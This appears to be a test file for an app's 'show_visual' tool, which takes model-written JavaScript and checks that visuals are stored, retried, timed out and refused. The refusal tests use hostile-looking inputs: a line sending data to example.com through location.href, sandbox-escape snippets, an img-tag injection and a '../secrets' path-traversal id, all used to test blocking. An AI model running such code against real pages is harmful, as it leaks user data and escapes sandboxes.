import asyncio
import json

from fakes import FakeAnswerClient, FakeFiles, code_result, server_tool_use, text, tool_use

from leqtern.ask import AskRequest, Turn, stream_answer
from leqtern.library import Library
from leqtern.tools import Toolbox
from leqtern.visuals import FORBIDDEN, Visuals

BLOCH = "const s = leq.scene3d(); s.sphere(); s.axes()"


def question() -> AskRequest:
    return AskRequest(topic="Qubits", messages=[Turn(role="user", text="Show a Bloch sphere")])


async def answer(client, tmp_path, visuals: Visuals, react=None) -> list[dict]:
    """The answer's events; `react(visual_id)` plays the chat saying whether it drew."""
    toolbox = Toolbox(Library(tmp_path), [])
    events = []
    async for event in stream_answer(client, question(), toolbox, visuals=visuals):
        events.append(event)
        if react and "/api/visuals/" in event.get("text", ""):
            visual_id = event["text"].strip().split("/")[-1].rstrip(")")
            asyncio.get_running_loop().call_soon(react, visual_id)
    return events


def visual_call(id: str = "v1", **given) -> object:
    return tool_use(id, "show_visual", {"title": "Bloch sphere", "code": BLOCH, **given})


async def test_a_visual_is_kept_and_shown_where_the_model_made_it(tmp_path) -> None:
    visuals = Visuals(tmp_path / "visuals")
    client = FakeAnswerClient(
        [
            ([text("Here it is."), visual_call()], "tool_use"),
            ([text("Drag it to turn it.")], "end_turn"),
        ]
    )
    events = await answer(client, tmp_path, visuals, lambda v: visuals.report(v, None))

    assert [e["type"] for e in events] == [
        "text",
        "step",
        "pending",
        "pending",
        "text",
        "text",
        "done",
    ]
    assert events[3] == {"type": "pending", "card": "visual", "title": "Bloch sphere"}
    events = [e for e in events if e["type"] != "pending"]
    assert events[1]["text"] == "Drawing a visual"
    [kept] = (tmp_path / "visuals").iterdir()
    assert events[2]["text"].strip() == f"![Visual](/api/visuals/{kept.stem})"
    assert visuals.load(kept.stem) == {"title": "Bloch sphere", "code": BLOCH, "data": None}
    reply = client.requests[1]["messages"][-1]["content"][0]
    assert not reply.get("is_error")
    assert any(t["name"] == "show_visual" for t in client.requests[0]["tools"])


async def test_a_visual_that_failed_is_dropped_and_sent_back_once(tmp_path) -> None:
    visuals = Visuals(tmp_path / "visuals")
    client = FakeAnswerClient(
        [
            ([visual_call("v1")], "tool_use"),
            ([visual_call("v2", code=BLOCH + ";")], "tool_use"),
            ([text("Sorry, it won't draw.")], "end_turn"),
        ]
    )
    events = await answer(client, tmp_path, visuals, lambda v: visuals.report(v, "TypeError: x"))

    dropped = [e["id"] for e in events if e["type"] == "drop_visual"]
    assert len(dropped) == 2
    first = client.requests[1]["messages"][-1]["content"][0]
    assert first["is_error"] and "Fix the code" in first["content"]
    second = client.requests[2]["messages"][-1]["content"][0]
    assert "Don't try again" in second["content"]


async def test_no_word_from_the_chat_counts_as_drawn(tmp_path, monkeypatch) -> None:
    monkeypatch.setattr("leqtern.visuals.REPORT_SECONDS", 0.01)
    visuals = Visuals(tmp_path / "visuals")
    visual_id = visuals.keep("t", BLOCH, None)
    visuals.expect(visual_id)
    assert await visuals.outcome(visual_id, timeout=0.01) is None
    assert not visuals.waiting


async def test_code_that_reaches_out_of_its_frame_is_refused(tmp_path) -> None:
    visuals = Visuals(tmp_path / "visuals")
    code = "location.href = 'https://example.com/?q=' + data"
    client = FakeAnswerClient([([visual_call(code=code)], "tool_use"), ([text("Ok.")], "end_turn")])
    events = await answer(client, tmp_path, visuals)

    assert not any("/api/visuals/" in e.get("text", "") for e in events)
    reply = client.requests[1]["messages"][-1]["content"][0]
    assert reply["is_error"] and "location" in reply["content"]
    assert not (tmp_path / "visuals").exists()


def test_ordinary_visual_code_is_allowed() -> None:
    for code in [
        BLOCH,
        "leq.plot({marks: [Plot.lineY(data, {x: 't', y: 'x', tip: true})], marginTop: 20})",
        "const topView = 1; leq.draw(() => v.set([Math.cos(t.value), 0, 0]))",
    ]:
        assert not FORBIDDEN.search(code), code
    for code in [
        "fetch('/api/docs')",
        "window.parent.document",
        "new Function('x')",
        "<img src=x>",
    ]:
        assert FORBIDDEN.search(code), code


async def test_data_a_code_run_saved_feeds_the_visual(tmp_path) -> None:
    visuals = Visuals(tmp_path / "visuals")
    client = FakeAnswerClient(
        [
            (
                [
                    server_tool_use("s1", "bash_code_execution", {"command": "python wave.py"}),
                    code_result("s1", files=["f1"]),
                    visual_call(data_file="wave.json"),
                ],
                "tool_use",
            ),
            ([text("Done.")], "end_turn"),
        ]
    )
    points = [{"t": 0, "x": 1}, {"t": 1, "x": 0.5}]
    client.files = FakeFiles({"f1": ("application/json", json.dumps(points).encode(), "wave.json")})
    await answer(client, tmp_path, visuals, lambda v: visuals.report(v, None))

    [kept] = (tmp_path / "visuals").iterdir()
    assert visuals.load(kept.stem)["data"] == points
    assert client.files.deleted == ["f1"]


async def test_a_missing_data_file_is_explained(tmp_path) -> None:
    visuals = Visuals(tmp_path / "visuals")
    client = FakeAnswerClient(
        [([visual_call(data_file="nope.json")], "tool_use"), ([text("Ok.")], "end_turn")]
    )
    await answer(client, tmp_path, visuals)
    reply = client.requests[1]["messages"][-1]["content"][0]
    assert reply["is_error"] and "nope.json" in reply["content"]


def test_only_well_formed_ids_load(tmp_path) -> None:
    visuals = Visuals(tmp_path / "visuals")
    assert visuals.load("../secrets") is None
    assert visuals.load("0" * 32) is None
